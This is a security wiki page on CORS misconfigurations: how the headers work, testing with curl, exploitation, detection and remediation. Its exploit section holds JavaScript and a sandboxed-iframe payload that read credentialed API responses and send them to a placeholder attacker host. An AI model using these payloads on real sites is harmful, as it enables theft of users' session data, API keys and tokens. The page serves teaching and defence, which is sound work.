# Cross-Origin Resource Sharing (CORS)

Cross-Origin Resource Sharing (CORS) is a browser mechanism that lets a server **selectively relax** the [[Same-Origin-Policy]] so that a page served from one origin can read responses from another origin. The server declares which foreign origins are trusted using a set of `Access-Control-*` response headers. CORS is not a server-side access control — it only tells the *browser* whether JavaScript on the calling page is allowed to read the response. When those headers are generated dynamically from the request without proper validation, an attacker-controlled site can be granted read access to authenticated responses, leading to sensitive data theft.

## How it works

When JavaScript makes a cross-origin request, the browser attaches an `Origin` header identifying the calling site. The server answers with:

- `Access-Control-Allow-Origin` (ACAO) — the single origin (or `*`) permitted to read the response.
- `Access-Control-Allow-Credentials` (ACAC) — `true` if cookies / HTTP auth may be sent and the credentialed response may be read.
- `Access-Control-Allow-Methods` / `Access-Control-Allow-Headers` — allowed methods/headers for "non-simple" requests.

For non-simple requests (custom headers, `PUT`/`DELETE`, non-form content types) the browser first sends a **preflight** `OPTIONS` request and only proceeds if the response approves it.

```http
GET /api/account HTTP/1.1
Host: api.victim.com
Origin: https://evil.com
Cookie: session=eyJ...

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
Content-Type: application/json

{"user":"alice","apiKey":"AKIA...","balance":42000}
```

The critical rule: **`Access-Control-Allow-Origin: *` cannot be combined with `Access-Control-Allow-Credentials: true`.** Browsers reject that pairing. Attackers therefore hunt for servers that *reflect* the arbitrary `Origin` value back into ACAO while also setting ACAC `true`.

## Common misconfigurations

| Misconfiguration | Server behaviour | Exploitable? |
| --- | --- | --- |
| **Origin reflection** | Echoes any `Origin` into ACAO, sets ACAC `true` | Yes — full credentialed read from any site |
| **`null` origin allowed** | `ACAO: null` accepted | Yes — reachable from sandboxed iframes / `data:` URLs |
| **Wildcard + credentials** | `ACAO: *` with `ACAC: true` | Browser blocks credentialed read, but `*` still leaks non-credentialed data |
| **Weak subdomain regex** | Matches `victim.com` anywhere in Origin | Yes — `victim.com.evil.com` or `eviltvictim.com` passes |
| **Trusted subdomain XSS** | `*.victim.com` all trusted | Yes if any subdomain has [[Cross-Site-Scripting(XSS)]] |
| **Trusting `http://` subdomains** | Insecure sibling origin trusted | Yes — MITM on the HTTP origin pivots to HTTPS API |

## How to identify / test

Send the target request with a forged `Origin` and inspect the reflected ACAO/ACAC headers.

```bash
# 1. Origin reflection: does the server echo an arbitrary origin?
curl -s -I -H "Origin: https://evil.com" https://api.victim.com/account \
  | grep -i "access-control"
# Look for:  Access-Control-Allow-Origin: https://evil.com
#            Access-Control-Allow-Credentials: true   <-- exploitable

# 2. null origin
curl -s -I -H "Origin: null" https://api.victim.com/account | grep -i access-control

# 3. Weak prefix/suffix regex (bypass a "must contain victim.com" check)
curl -s -I -H "Origin: https://victim.com.evil.com" https://api.victim.com/account | grep -i access-control
curl -s -I -H "Origin: https://eviltvictim.com"    https://api.victim.com/account | grep -i access-control

# 4. Trusted-subdomain check
curl -s -I -H "Origin: https://sub.victim.com" https://api.victim.com/account | grep -i access-control
```

Decision rule while testing:

- `ACAO` reflects your `Origin` **and** `ACAC: true`  ->  high-impact, credentialed exfiltration.
- `ACAO: *` (no credentials)  ->  only exploitable for data that needs no authentication.
- `ACAO: null` accepted  ->  exploitable from a sandboxed iframe.

Automate discovery with **CORScanner** (`python cors_scan.py -u https://api.victim.com`) or **Corsy** (`python corsy.py -u https://api.victim.com`), and pivot into Burp Repeater to confirm by hand.

## Example exploit

Given a server that reflects `Origin` and returns credentials, this page hosted on `evil.com` steals the victim's API key when they visit while logged in:

```javascript
// Hosted on https://evil.com — runs in the victim's authenticated browser
const xhr = new XMLHttpRequest();
xhr.onload = function () {
  // Exfiltrate the cross-origin response to the attacker's server
  fetch('https://evil.com/collect?d=' + encodeURIComponent(xhr.responseText));
};
xhr.open('GET', 'https://api.victim.com/account', true);
xhr.withCredentials = true;   // send the victim's session cookie
xhr.send();
```

Exploiting a `null`-origin allowlist — a sandboxed iframe produces `Origin: null`:

```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://api.victim.com/account', {credentials:'include'})
      .then(r => r.text())
      .then(d => navigator.sendBeacon('https://evil.com/collect', d));
  &lt;/script&gt;">
</iframe>
```

## Impact

- Theft of sensitive, session-authenticated data (PII, API keys, tokens, CSRF tokens).
- A stolen anti-CSRF token can chain into [[Cross-site-Request-Forgery-(CSRF-XSRF)]] against state-changing endpoints.
- If write endpoints are CORS-exposed, attacker JS can perform actions as the victim.
- Reading a bearer/JWT from a response enables full session hijack — see [[JSON-Web-Tokens(JWT)]].

## Detection (blue team)

- Alert on responses where `Access-Control-Allow-Origin` equals the request `Origin` for a value **not** on an approved allowlist.
- Flag any response pairing `ACAO: *` (or a reflected origin) with `ACAC: true`.
- Log and review `Origin` headers containing look-alike domains (`victim.com.evil`, `victimXcom`) hitting authenticated APIs.
- WAF rule: block/monitor cross-origin credentialed reads from unknown origins.

## Remediation / secure configuration

- **Use a strict server-side allowlist** of exact, fully-qualified trusted origins. Do not reflect the `Origin` header verbatim.
- Never combine `Access-Control-Allow-Credentials: true` with a wildcard or a reflected origin — only with a specific, vetted origin.
- Reject the literal `Origin: null`; never add `null` to the allowlist.
- Validate the *whole* origin string (scheme + host + port) with exact matching, not substring / regex `contains`.
- Trust only HTTPS origins; do not extend trust to `http://` siblings.
- Treat every trusted subdomain as part of your attack surface — one XSS on `*.victim.com` defeats a subdomain allowlist.
- Keep CORS in defence-in-depth: it is not a substitute for authentication and authorization on the endpoint.

```text
# Example of a safe check (pseudocode)
allowed = {"https://app.victim.com", "https://admin.victim.com"}
if request.origin in allowed:
    resp.header["Access-Control-Allow-Origin"] = request.origin
    resp.header["Access-Control-Allow-Credentials"] = "true"
    resp.header["Vary"] = "Origin"   # cache correctness
# else: emit no ACAO header at all
```

## References

- PortSwigger Web Security Academy — Cross-origin resource sharing (CORS)
- MDN Web Docs — Cross-Origin Resource Sharing (CORS)
- OWASP — HTML5 Security Cheat Sheet / CORS section
- Tools: CORScanner, Corsy, Burp Suite

## Related
- [[Same-Origin-Policy]] — the policy CORS selectively relaxes
- [[Cross-Site-Scripting(XSS)]] — XSS amplifies CORS misconfiguration impact
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — stolen CSRF tokens chain into CSRF
- [[JSON-Web-Tokens(JWT)]] — leaked tokens enable session hijack
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — related response-header hardening
- [[Web-Application-Penetration-Test]] — web testing hub
